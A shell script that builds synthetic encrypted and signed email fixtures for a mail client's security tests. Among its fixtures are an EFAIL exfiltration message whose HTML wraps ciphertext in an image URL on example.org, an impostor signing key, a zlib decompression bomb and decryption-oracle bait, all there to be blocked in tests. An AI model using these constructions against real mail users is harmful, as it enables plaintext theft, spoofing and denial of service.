#!/usr/bin/env bash
# Makes the PGP/MIME and inline PGP message fixtures (*.eml) in this folder
# with GnuPG (#526), from the committed alice key, so the keys don't change.
# README.md lists each one and what reading it must give.
#
# Every message is synthetic test data with example.org identities (RFC 2606).
# Each encrypted fixture's cleartext entity is committed next to it as
# *.inner.eml and holds a unique canary-<hex> token, for the no-plaintext-on-
# disk tests. Run from this folder:
#
#   bash make-mime.sh
#
# It uses a fresh, temporary GNUPGHOME, so it never touches your own keyring.
# The "mallory" key it makes (a self-made key claiming alice's address) is
# thrown away after signing; its public key is kept for the tests.
set -euo pipefail

export GNUPGHOME
GNUPGHOME="$(mktemp -d)"
WORK="$(mktemp -d)"
trap 'gpgconf --kill all >/dev/null 2>&1 || true; rm -rf "$GNUPGHOME" "$WORK"' EXIT

# python3 where it exists, else python (Windows).
PY="$(python3 -c "" >/dev/null 2>&1 && echo python3 || echo python)"

g() { gpg --batch --yes --quiet --utf8-strings --pinentry-mode loopback --trust-model always "$@"; }

g --passphrase '' --import alice.sec.asc
# An attacker's own key with alice's address as its user id (#526 spec
# amendment): it signs, but it isn't the key on file for alice.
g --passphrase '' --quick-gen-key 'Alice Example <alice@example.org>' ed25519 sign never
MALLORY="$(gpg --batch --with-colons --list-keys alice@example.org | awk -F: '$1=="fpr"{print $10}' | tail -1)"
ALICE="$(gpg --batch --with-colons --list-secret-keys alice@example.org | awk -F: '$1=="fpr"{print $10; exit}')"
g --armor --output mallory-claims-alice.pub.asc --export "$MALLORY"

# CRLF line ends, as MIME is sent (RFC 5322 §2.1).
crlf() { sed 's/$/\r/'; }
# A signed entity, written without its final line break: the CRLF before the
# next "--sig-b1" belongs to the boundary (RFC 1847 §2.1, RFC 3156 §5), so the
# signature covers everything up to it and no more.
entity() { printf "$1" | crlf | head -c -2 > "$2"; }
# subst IN OUT OLD NEW: OUT is IN with its one OLD replaced by NEW, byte for
# byte (Git Bash's sed would drop the CRs).
subst() {
	"$PY" -c 'import sys
i, o, a, b = sys.argv[1:]
d = open(i, "rb").read()
assert d.count(a.encode()) == 1, a
open(o, "wb").write(d.replace(a.encode(), b.encode()))' "$@"
}

HDR='From: Alice Example <alice@example.org>
To: Bob Example <bob@example.org>
Date: Thu, 03 Dec 2026 12:00:00 +0000
MIME-Version: 1.0'

# encrypted_eml OUT INNER [OUTER_EXTRA]: OUT is a multipart/encrypted (RFC 3156
# §4) holding INNER encrypted to alice; extra gpg options come after.
# By fingerprint: once mallory has an encryption subkey, alice@example.org
# names two keys and GnuPG would pick the wrong one.
encrypt_to() { g --armor --recipient "$ALICE" "$@"; }
mime_encrypted() {
	local out=$1 inner=$2 subject=$3
	shift 3
	encrypt_to "$@" --output "$WORK/ct.asc" --encrypt "$inner"
	{
		printf '%s\nSubject: %s\nMessage-ID: <%s@example.org>\n' "$HDR" "$subject" "${out%.eml}"
		printf 'Content-Type: multipart/encrypted; protocol="application/pgp-encrypted";\n boundary="enc-b1"\n\n'
		printf 'This is an OpenPGP/MIME encrypted message (RFC 3156).\n'
		printf -- '--enc-b1\nContent-Type: application/pgp-encrypted\nContent-Description: PGP/MIME version identification\n\nVersion: 1\n\n'
		printf -- '--enc-b1\nContent-Type: application/octet-stream; name="encrypted.asc"\nContent-Disposition: inline; filename="encrypted.asc"\n\n'
		tr -d '\r' < "$WORK/ct.asc"
		printf -- '\n--enc-b1--\n'
	} | crlf > "$out"
}

# --- Encrypted (RFC 3156 §4) -----------------------------------------------

printf 'Content-Type: text/plain; charset=utf-8\n\nHello Bob, this is canary-6f1c2a9e0d4b7e35, an encrypted example.\n' | crlf > encrypted.inner.eml
mime_encrypted encrypted.eml encrypted.inner.eml 'Encrypted example'

# HTML with a cid: image, both inside the encryption (spec tricky input 8),
# and a remote image that must stay blocked.
{
	printf 'Content-Type: multipart/related; boundary="rel-b1"\n\n'
	printf -- '--rel-b1\nContent-Type: text/html; charset=utf-8\n\n'
	printf '<p>canary-a83d5f10c2e97b64 <img src="cid:logo@example.org"> <img src="https://example.org/track.png"></p>\n'
	printf -- '--rel-b1\nContent-Type: image/png\nContent-ID: <logo@example.org>\nContent-Transfer-Encoding: base64\n\n'
	printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==\n'
	printf -- '--rel-b1--\n'
} | crlf > encrypted-html-cid.inner.eml
mime_encrypted encrypted-html-cid.eml encrypted-html-cid.inner.eml 'Encrypted HTML example'

# Encrypted only to a key we don't hold: the attacker's key (sign-only, so add
# an encryption subkey just for this).
g --passphrase '' --quick-add-key "$MALLORY" cv25519 encr never
printf 'Content-Type: text/plain; charset=utf-8\n\ncanary-2b7e41d09f6c3a85 for someone else.\n' | crlf > encrypted-other-key.inner.eml
{
	g --armor --recipient "$MALLORY" --output "$WORK/ct.asc" --encrypt encrypted-other-key.inner.eml
	printf '%s\nSubject: Encrypted to someone else\nMessage-ID: <encrypted-other-key@example.org>\n' "$HDR"
	printf 'Content-Type: multipart/encrypted; protocol="application/pgp-encrypted"; boundary="enc-b1"\n\n'
	printf -- '--enc-b1\nContent-Type: application/pgp-encrypted\n\nVersion: 1\n\n'
	printf -- '--enc-b1\nContent-Type: application/octet-stream\n\n'
	tr -d '\r' < "$WORK/ct.asc"
	printf -- '\n--enc-b1--\n'
} | crlf > encrypted-other-key.eml

# Signed by alice inside the encryption, as one OpenPGP message (§6.2).
printf 'Content-Type: text/plain; charset=utf-8\n\ncanary-d4096be1735fa2c8, signed and encrypted together.\n' | crlf > signed-encrypted-combined.inner.eml
mime_encrypted signed-encrypted-combined.eml signed-encrypted-combined.inner.eml 'Combined' --passphrase '' --local-user "$ALICE" --sign

# Signed (multipart/signed), then encrypted (§6.1): the inner entity is itself
# a multipart/signed.
entity 'Content-Type: text/plain; charset=utf-8\n\ncanary-90e3c6a1b5d27f48, signed then encrypted.\n' "$WORK/s.txt"
g --passphrase '' --armor --local-user "$ALICE" --digest-algo SHA256 --output "$WORK/s.sig" --detach-sign "$WORK/s.txt"
{
	printf 'Content-Type: multipart/signed; micalg=pgp-sha256; protocol="application/pgp-signature"; boundary="sig-b1"\n\n'
	printf -- '--sig-b1\n'
	tr -d '\r' < "$WORK/s.txt"
	printf -- '\n--sig-b1\nContent-Type: application/pgp-signature; name="signature.asc"\n\n'
	tr -d '\r' < "$WORK/s.sig"
	printf -- '\n--sig-b1--\n'
} | crlf > signed-then-encrypted.inner.eml
mime_encrypted signed-then-encrypted.eml signed-then-encrypted.inner.eml 'Signed then encrypted'

# The plaintext is a zlib bomb: 40 MiB of one letter (spec tricky input 7).
{ printf 'Content-Type: text/plain\r\n\r\n'; head -c 41943040 /dev/zero | tr '\0' 'a'; } > "$WORK/bomb.txt"
encrypt_to --compress-algo zlib --compress-level 9 --output "$WORK/ct.asc" --encrypt "$WORK/bomb.txt"
{
	printf '%s\nSubject: Bomb\nMessage-ID: <encrypted-bomb@example.org>\n' "$HDR"
	printf 'Content-Type: multipart/encrypted; protocol="application/pgp-encrypted"; boundary="enc-b1"\n\n'
	printf -- '--enc-b1\nContent-Type: application/pgp-encrypted\n\nVersion: 1\n\n'
	printf -- '--enc-b1\nContent-Type: application/octet-stream\n\n'
	tr -d '\r' < "$WORK/ct.asc"
	printf -- '\n--enc-b1--\n'
} | crlf > encrypted-bomb.eml

# No integrity protection (a SED packet, no MDC): EFAIL's malleable kind.
# GnuPG 2.4 still writes it for a 64-bit block cipher when asked to.
printf 'Content-Type: text/plain\n\ncanary-5ea0b3c87d1f2964 without integrity protection.\n' | crlf > "$WORK/sed.txt"
g --armor --rfc2440 --cipher-algo CAST5 --recipient "$ALICE" --output "$WORK/ct.asc" --encrypt "$WORK/sed.txt" 2>/dev/null
{
	printf '%s\nSubject: No MDC\nMessage-ID: <encrypted-no-mdc@example.org>\n' "$HDR"
	printf 'Content-Type: multipart/encrypted; protocol="application/pgp-encrypted"; boundary="enc-b1"\n\n'
	printf -- '--enc-b1\nContent-Type: application/pgp-encrypted\n\nVersion: 1\n\n'
	printf -- '--enc-b1\nContent-Type: application/octet-stream\n\n'
	tr -d '\r' < "$WORK/ct.asc"
	printf -- '\n--enc-b1--\n'
} | crlf > encrypted-no-mdc.eml

# Malformed structure (spec tricky input 6): a wrong Version, and the two
# parts swapped. Both reuse encrypted.eml's ciphertext.
subst encrypted.eml encrypted-bad-version.eml '
Version: 1' '
Version: 2'
"$PY" - <<'EOF'
data = open("encrypted.eml", "rb").read()
head, rest = data.split(b"--enc-b1\r\n", 1)
first, second = rest.split(b"--enc-b1\r\n", 1)
second, tail = second.split(b"\r\n--enc-b1--", 1)
open("encrypted-swapped.eml", "wb").write(
    head + b"--enc-b1\r\n" + second + b"\r\n--enc-b1\r\n" + first.rstrip(b"\r\n") + b"\r\n--enc-b1--" + tail
)
EOF

# The encrypted part as the only part of a multipart/mixed (opened), and next
# to an unencrypted part (not opened: the decryption-oracle rule).
"$PY" - <<'EOF'
data = open("encrypted.eml", "rb").read()
head, body = data.split(b"\r\n\r\n", 1)
lines = [l for l in head.split(b"\r\n") if not l.startswith(b"Content-Type:") and not l.startswith(b" boundary=")]
lines = [l.replace(b"<encrypted@", b"<NAME@") for l in lines]
enc_hdr = b'Content-Type: multipart/encrypted; protocol="application/pgp-encrypted";\r\n boundary="enc-b1"'
def mixed(name, extra):
    h = b"\r\n".join(l.replace(b"NAME", name.encode()) for l in lines)
    out = h + b'\r\nContent-Type: multipart/mixed; boundary="mix-b1"\r\n\r\n'
    out += extra.get("before", b"")
    out += b"--mix-b1\r\n" + enc_hdr + b"\r\n\r\n" + body.rstrip(b"\r\n") + b"\r\n"
    out += extra.get("after", b"")
    out += b"--mix-b1--\r\n"
    open(name + ".eml", "wb").write(out)
mixed("encrypted-in-mixed-sole", {})
# EFAIL direct exfiltration (spec test oracle): an unencrypted HTML part opens
# an attribute before the encrypted part and closes it after.
mixed("encrypted-in-mixed-efail", {
    "before": b'--mix-b1\r\nContent-Type: text/html\r\n\r\n<img src="http://example.org/?\r\n',
    "after": b'--mix-b1\r\nContent-Type: text/html\r\n\r\n">\r\n',
})
EOF

# Someone else's message wraps the old ciphertext as a forwarded message: never
# opened automatically (decryption oracle).
{
	printf 'From: Mallory Example <mallory@example.org>\nTo: Bob Example <bob@example.org>\nSubject: Fwd: Encrypted example\nDate: Thu, 03 Dec 2026 13:00:00 +0000\nMessage-ID: <forwarded-ciphertext@example.org>\nMIME-Version: 1.0\n'
	printf 'Content-Type: multipart/mixed; boundary="mix-b1"\n\n'
	printf -- '--mix-b1\nContent-Type: text/plain\n\nPlease reply and quote this.\n'
	printf -- '--mix-b1\nContent-Type: message/rfc822\n\n'
	tr -d '\r' < encrypted.eml
	printf -- '--mix-b1--\n'
} | crlf > forwarded-ciphertext.eml

# --- Signed (RFC 3156 §5) ---------------------------------------------------

# mime_signed OUT ENTITY SUBJECT [GPG OPTIONS]: signs ENTITY (CRLF) detached.
mime_signed() {
	local out=$1 entity=$2 subject=$3
	shift 3
	g --passphrase '' --armor --digest-algo SHA256 "$@" --output "$WORK/sig.asc" --detach-sign "$entity"
	{
		printf '%s\nSubject: %s\nMessage-ID: <%s@example.org>\n' "$HDR" "$subject" "${out%.eml}"
		printf 'Content-Type: multipart/signed; micalg=pgp-sha256;\n protocol="application/pgp-signature"; boundary="sig-b1"\n\n'
		printf 'This is an OpenPGP/MIME signed message (RFC 3156).\n'
		printf -- '--sig-b1\n'
		tr -d '\r' < "$entity"
		printf -- '\n--sig-b1\nContent-Type: application/pgp-signature; name="signature.asc"\nContent-Description: OpenPGP digital signature\n\n'
		tr -d '\r' < "$WORK/sig.asc"
		printf -- '\n--sig-b1--\n'
	} | crlf > "$out"
}

entity 'Content-Type: text/plain; charset=utf-8\n\nA signed example from Alice.\nSecond line.\n' "$WORK/e.txt"
mime_signed signed.eml "$WORK/e.txt" 'Signed example' --local-user "$ALICE"
# The same, signed by the attacker's key that claims alice's address.
mime_signed signed-by-impostor.eml "$WORK/e.txt" 'Signed example' --local-user "$MALLORY"

# Stored with LF line ends (spec tricky input 1): canonicalised to CRLF, valid.
tr -d '\r' < signed.eml > signed-lf.eml

# Trailing whitespace in the signed text, stripped in transit: no longer valid.
entity 'Content-Type: text/plain; charset=utf-8\n\nTrailing spaces here:   \nEnd.\n' "$WORK/ws.txt"
mime_signed signed-trailing-space.eml "$WORK/ws.txt" 'Trailing space' --local-user "$ALICE"
subst signed-trailing-space.eml signed-trailing-space-stripped.eml 'here:   ' 'here:'

# micalg says SHA-1, the signature is SHA-256 (spec tricky input 2).
subst signed.eml signed-micalg-mismatch.eml 'micalg=pgp-sha256;' 'micalg=pgp-sha1;'

# One byte of the signed text changed.
subst signed.eml signed-changed.eml 'from Alice.' 'from Alicf.'

# Forged structure (spec tricky input 5): another protocol, and no signature part.
subst signed.eml signed-wrong-protocol.eml 'protocol="application/pgp-signature"' 'protocol="application/pkcs7-signature"'
"$PY" - <<'EOF'
data = open("signed.eml", "rb").read()
head, rest = data.split(b"\r\n--sig-b1\r\nContent-Type: application/pgp-signature", 1)
open("signed-no-signature.eml", "wb").write(head + b"\r\n--sig-b1--\r\n")
EOF

# A list footer added after the signed part (coverage Partial).
"$PY" - <<'EOF'
data = open("signed.eml", "rb").read()
head, body = data.split(b"\r\n\r\n", 1)
lines = [l for l in head.split(b"\r\n") if not l.startswith(b"Content-Type:") and not l.startswith(b" protocol=")]
lines = [l.replace(b"<signed@", b"<signed-with-footer@") for l in lines]
sig_hdr = b'Content-Type: multipart/signed; micalg=pgp-sha256;\r\n protocol="application/pgp-signature"; boundary="sig-b1"'
out = b"\r\n".join(lines) + b'\r\nContent-Type: multipart/mixed; boundary="mix-b1"\r\n\r\n'
out += b"--mix-b1\r\n" + sig_hdr + b"\r\n\r\n" + body.rstrip(b"\r\n") + b"\r\n"
out += b"--mix-b1\r\nContent-Type: text/plain\r\n\r\nexample-list mailing list footer\r\n--mix-b1--\r\n"
open("signed-with-footer.eml", "wb").write(out)
EOF

# --- Inline PGP in text/plain ------------------------------------------------

inline_eml() {
	local out=$1 subject=$2 body=$3
	{
		printf '%s\nSubject: %s\nMessage-ID: <%s@example.org>\n' "$HDR" "$subject" "${out%.eml}"
		printf 'Content-Type: text/plain; charset=utf-8\n\n'
		tr -d '\r' < "$body"
	} | crlf > "$out"
}

printf 'Hello Bob, inline canary-1c8f07e4a29b6d53.\n' > inline-encrypted.inner.txt
encrypt_to --output "$WORK/in.asc" --encrypt inline-encrypted.inner.txt
inline_eml inline-encrypted.eml 'Inline encrypted' "$WORK/in.asc"
{ printf 'Text outside the block.\n\n'; cat "$WORK/in.asc"; printf '\nMore text after it.\n'; } > "$WORK/in2.txt"
inline_eml inline-encrypted-partial.eml 'Inline encrypted with text around it' "$WORK/in2.txt"

printf -- 'Signed inline by Alice.\n- not a list\n-----BEGIN not armor\n' > "$WORK/cs.txt"
g --passphrase '' --local-user "$ALICE" --output "$WORK/cs.asc" --clearsign "$WORK/cs.txt"
inline_eml inline-signed.eml 'Inline signed' "$WORK/cs.asc"
{ printf 'Unsigned text before.\n'; cat "$WORK/cs.asc"; printf 'Unsigned footer after.\n'; } > "$WORK/cs2.txt"
inline_eml inline-signed-partial.eml 'Inline signed with text around it' "$WORK/cs2.txt"
{ printf '> Quoted from an earlier mail:\n'; cat "$WORK/in.asc"; printf '\n'; cat "$WORK/cs.asc"; } > "$WORK/q.txt"
inline_eml inline-quoted-then-signed.eml 'Quoted ciphertext, then a signed block' "$WORK/q.txt"
{ printf -- '-----BEGIN PGP SIGNED MESSAGE-----\nHash: SHA512\n\nCut off here.\n\n'; cat "$WORK/cs.asc"; } > "$WORK/cut.txt"
inline_eml inline-cut-off-then-signed.eml 'A cut-off signed block, then a whole one' "$WORK/cut.txt"
{ printf '\357\273\277'; cat "$WORK/in.asc"; } > "$WORK/bom.txt"
inline_eml inline-bom-encrypted.eml 'Inline encrypted after a byte-order mark' "$WORK/bom.txt"

